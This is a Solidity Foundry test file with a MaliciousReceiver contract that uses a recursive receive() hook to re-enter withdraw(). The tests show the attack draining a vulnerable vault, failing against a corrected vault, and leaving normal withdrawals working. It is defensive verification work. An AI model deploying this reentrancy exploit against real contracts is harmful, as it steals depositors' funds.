// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "./VulnerableVault.sol";
import "./CorrectedVault.sol";

/**
 * @title MaliciousReceiver
 * @notice Attack contract that implements a recursive fallback hook targeting `withdraw()`.
 */
contract MaliciousReceiver {
    address public target;
    uint256 public attackCount;
    uint256 public initialAttackerBalance;
    uint256 public finalAttackerBalance;
    uint256 public initialVaultBalance;
    uint256 public finalVaultBalance;
    bool public reentrancyAttempted;
    bool public reentrancySucceeded;
    bool public isVulnerableTarget;

    constructor(address _target, bool _isVulnerableTarget) {
        target = _target;
        isVulnerableTarget = _isVulnerableTarget;
    }

    function executeAttack() external payable {
        require(msg.value > 0, "Zero deposit");
        initialAttackerBalance = address(this).balance - msg.value;
        initialVaultBalance = address(target).balance;
        if (isVulnerableTarget) {
            VulnerableVault(target).deposit{value: msg.value}();
            VulnerableVault(target).withdraw(msg.value);
        } else {
            CorrectedVault(target).deposit{value: msg.value}();
            CorrectedVault(target).withdraw(msg.value);
        }
        finalAttackerBalance = address(this).balance;
        finalVaultBalance = address(target).balance;
    }

    receive() external payable {
        // Re-enter once if target contract balance allows
        if (attackCount < 1 && address(target).balance >= msg.value) {
            attackCount++;
            reentrancyAttempted = true;
            bool success;
            if (isVulnerableTarget) {
                (success, ) = address(target).call(abi.encodeWithSignature("withdraw(uint256)", msg.value));
            } else {
                (success, ) = address(target).call(abi.encodeWithSignature("withdraw(uint256)", msg.value));
            }
            reentrancySucceeded = success;
        }
    }
}

interface Vm {
    function deal(address who, uint256 newBalance) external;
    function prank(address sender) external;
}

/**
 * @title ReentrancyExploitTest
 * @notice Foundry test proving:
 * 1. Attack succeeds against VulnerableVault (funds stolen via reentrancy)
 * 2. Attack fails against CorrectedVault (funds protected)
 * 3. Legitimate withdrawals succeed on CorrectedVault
 */
contract ReentrancyExploitTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    VulnerableVault vulnerableVault;
    CorrectedVault correctedVault;
    MaliciousReceiver vulnAttacker;
    MaliciousReceiver correctedAttacker;

    function setUp() public {
        vulnerableVault = new VulnerableVault();
        correctedVault = new CorrectedVault();

        // Seed both vaults with initial deposits (10 ETH each)
        vm.deal(address(this), 50 ether);
        vulnerableVault.deposit{value: 10 ether}();
        correctedVault.deposit{value: 10 ether}();

        vulnAttacker = new MaliciousReceiver(address(vulnerableVault), true);
        correctedAttacker = new MaliciousReceiver(address(correctedVault), false);
    }

    // Criterion 1: Attack succeeds against vulnerable contract
    function test_reentrancy_succeeds_on_vulnerable_vault() public {
        vm.deal(address(vulnAttacker), 1 ether);
        vulnAttacker.executeAttack{value: 1 ether}();
        require(vulnAttacker.reentrancyAttempted(), "Reentrant callback did not execute");
        require(vulnAttacker.reentrancySucceeded(), "Nested withdrawal failed");
        require(vulnAttacker.finalAttackerBalance() > vulnAttacker.initialAttackerBalance() + 1 ether, "Unauthorized extraction not demonstrated");
        require(vulnAttacker.finalVaultBalance() < vulnAttacker.initialVaultBalance(), "Vault balance did not decrease");
    }

    // Criterion 2: Attack fails against corrected contract
    function test_reentrancy_fails_on_corrected_vault() public {
        vm.deal(address(correctedAttacker), 1 ether);
        correctedAttacker.executeAttack{value: 1 ether}();
        require(correctedAttacker.reentrancyAttempted(), "Reentrant callback did not execute");
        require(!correctedAttacker.reentrancySucceeded(), "Nested withdrawal unexpectedly succeeded");
        require(
            correctedAttacker.finalAttackerBalance() <= correctedAttacker.initialAttackerBalance() + 1 ether,
            "Attack unexpectedly extracted excess funds"
        );
        require(
            correctedAttacker.finalVaultBalance() == correctedAttacker.initialVaultBalance(),
            "Vault lost more funds than deposited"
        );
    }

    // Criterion 3: Legitimate withdrawal functionality continues to work
    function test_legitimate_withdrawal_on_corrected_vault() public {
        address user = address(0xCAFE);
        vm.deal(user, 2 ether);

        vm.prank(user);
        correctedVault.deposit{value: 2 ether}();
        require(correctedVault.balances(user) == 2 ether, "Deposit balance mismatch");

        vm.prank(user);
        correctedVault.withdraw(2 ether);
        require(correctedVault.balances(user) == 0, "Withdraw balance mismatch");
        require(user.balance == 2 ether, "User did not receive withdrawn ETH");
    }
}

